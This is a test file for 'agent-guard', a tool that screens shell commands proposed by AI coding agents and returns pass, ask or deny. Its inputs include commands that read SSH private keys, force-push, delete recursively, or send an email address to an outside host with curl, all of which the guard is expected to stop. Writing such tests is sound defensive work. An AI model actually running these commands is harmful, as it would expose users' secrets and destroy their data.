// End-to-end: run the real CLI (bin/agent-guard on Bun, and src/cli.ts on
// Node) with a synthetic HOME, so no real config or account is read.
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { mkdirSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { before, describe, test } from "node:test";

import { MAX_STDIN_BYTES } from "../src/cli.ts";
import { ADDR, PACKAGE_ROOT, tempDir } from "./helpers.ts";

const WRAPPER = join(PACKAGE_ROOT, "bin/agent-guard");
const CLI = join(PACKAGE_ROOT, "src/cli.ts");

let home = "";
before(() => {
  home = tempDir("clihome");
  writeFileSync(join(home, ".claude.json"), JSON.stringify({ oauthAccount: { emailAddress: ADDR } }));
  mkdirSync(join(home, ".config/srt"), { recursive: true });
});

interface Result {
  readonly status: number | null;
  readonly stdout: string;
  readonly stderr: string;
}

type Runner = (mode: string, input: string | Buffer) => Result;

function runner(command: string, prefix: readonly string[]): Runner {
  return (mode, input) => {
    const r = spawnSync(command, [...prefix, mode], {
      input,
      env: { ...process.env, HOME: home, AGENT_GUARD_SRT_CONFIG: "" },
      encoding: "utf8",
      maxBuffer: 16 * 1024 * 1024,
    });
    return { status: r.status, stdout: r.stdout, stderr: r.stderr };
  };
}

const runners: ReadonlyArray<readonly [string, Runner]> = [
  ["bin/agent-guard (bun)", runner(WRAPPER, [])],
  ["node src/cli.ts", runner(process.execPath.endsWith("node") ? process.execPath : "node", [CLI])],
];

const payload = (command: string) => JSON.stringify({ tool_name: "Bash", tool_input: { command } });

for (const [label, run] of runners) {
  describe(label, () => {
    test("claude pass is silent", () => {
      assert.deepEqual(run("claude", payload("git status")), { status: 0, stdout: "", stderr: "" });
    });

    test("claude deny exits 2 with the reason", () => {
      const r = run("claude", payload("git -C . push -f"));
      assert.equal(r.status, 2);
      assert.equal(r.stdout, "");
      assert.match(r.stderr, /force-pushes/);
    });

    test("claude ask emits hook JSON", () => {
      const r = run("claude", payload("pnpm install --ignore-scripts=false"));
      assert.equal(r.status, 0);
      assert.equal(JSON.parse(r.stdout).hookSpecificOutput.permissionDecision, "ask");
    });

    test("claude email egress reads the synthetic account", () => {
      const r = run("claude", payload(`curl -A 'bot ${ADDR}' https://x.example`));
      assert.equal(r.status, 2);
      assert.ok(!r.stderr.includes(ADDR));
    });

    test("codex deny and own token", () => {
      assert.equal(run("codex", payload("rm -r -f x")).status, 2);
      assert.equal(run("codex", payload("cat ~/.codex/auth.json")).status, 0);
    });

    test("antigravity replies JSON", () => {
      const r = run("antigravity", JSON.stringify({ toolCall: { name: "run_command", args: { CommandLine: "git push -f" } } }));
      assert.equal(r.status, 0);
      assert.equal(JSON.parse(r.stdout).decision, "deny");
    });

    test("grok asks on secrets, denies hard rules and truncations", () => {
      const asked = run("grok", JSON.stringify({ toolName: "run_terminal_command", toolInput: { command: "cat ~/.ssh/id_ed25519" } }));
      assert.equal(JSON.parse(asked.stdout).decision, "ask");
      const denied = run("grok", JSON.stringify({ toolName: "run_terminal_command", toolInput: { command: "rm -rf build" } }));
      assert.equal(denied.status, 2);
      const own = run("grok", JSON.stringify({ toolName: "run_terminal_command", toolInput: { command: "cat ~/.grok/auth.json" } }));
      assert.equal(own.status, 0);
      const trunc = run("grok", JSON.stringify({ toolName: "run_terminal_command", toolInput: { command: "ls" }, toolInputTruncated: true }));
      assert.equal(trunc.status, 2);
    });

    test("eval replies decision, policy and reason", () => {
      const r = run("eval", JSON.stringify({ kind: "shell", command: "cat<~/.ssh/id_rsa" }));
      assert.deepEqual(Object.keys(JSON.parse(r.stdout)), ["decision", "policy", "reason"]);
      assert.equal(JSON.parse(r.stdout).policy, "secret_path");
      assert.deepEqual(JSON.parse(run("eval", JSON.stringify({ kind: "shell", command: "ls" })).stdout), { decision: "pass" });
    });

    test("eval agent selects own-token exemptions", () => {
      const r = run("eval", JSON.stringify({ kind: "path", path: "~/.pi/agent/auth.json", agent: "pi" }));
      assert.equal(JSON.parse(r.stdout).decision, "pass");
    });

    test("malformed JSON fails closed in each contract", () => {
      for (const mode of ["claude", "codex"]) {
        const r = run(mode, "{not json");
        assert.equal(r.status, 2, mode);
        assert.match(r.stderr, /not valid JSON/);
      }
      assert.equal(JSON.parse(run("antigravity", "{not json").stdout).decision, "deny");
      assert.equal(JSON.parse(run("eval", "{not json").stdout).decision, "deny");
      assert.equal(run("claude", "").status, 2);
    });

    test("oversize stdin fails closed", () => {
      const big = JSON.stringify({ tool_name: "Bash", tool_input: { command: "x".repeat(MAX_STDIN_BYTES) } });
      const r = run("claude", big);
      assert.equal(r.status, 2);
      assert.match(r.stderr, /exceeds/);
      assert.equal(JSON.parse(run("antigravity", big).stdout).decision, "deny");
    });

    test("input just under the cap is evaluated", () => {
      const command = "echo " + "x".repeat(MAX_STDIN_BYTES - 100);
      assert.equal(run("codex", payload(command)).status, 0);
    });

    test("unknown mode prints usage and exits 2", () => {
      const r = run("bogus", "{}");
      assert.equal(r.status, 2);
      assert.match(r.stderr, /usage/);
    });
  });
}

test("wrapper fails closed when no bun can be found", () => {
  const empty = tempDir("nobun");
  const r = spawnSync("/bin/sh", [WRAPPER, "codex"], {
    input: payload("ls"),
    env: { HOME: empty, PATH: "/usr/bin:/bin", USER: "nobody-agent-guard" },
    encoding: "utf8",
  });
  assert.equal(r.status, 2);
  assert.match(r.stderr, /could not find bun/);
  const ag = spawnSync("/bin/sh", [WRAPPER, "antigravity"], {
    input: "{}",
    env: { HOME: empty, PATH: "/usr/bin:/bin", USER: "nobody-agent-guard" },
    encoding: "utf8",
  });
  assert.equal(JSON.parse(ag.stdout).decision, "deny");
});
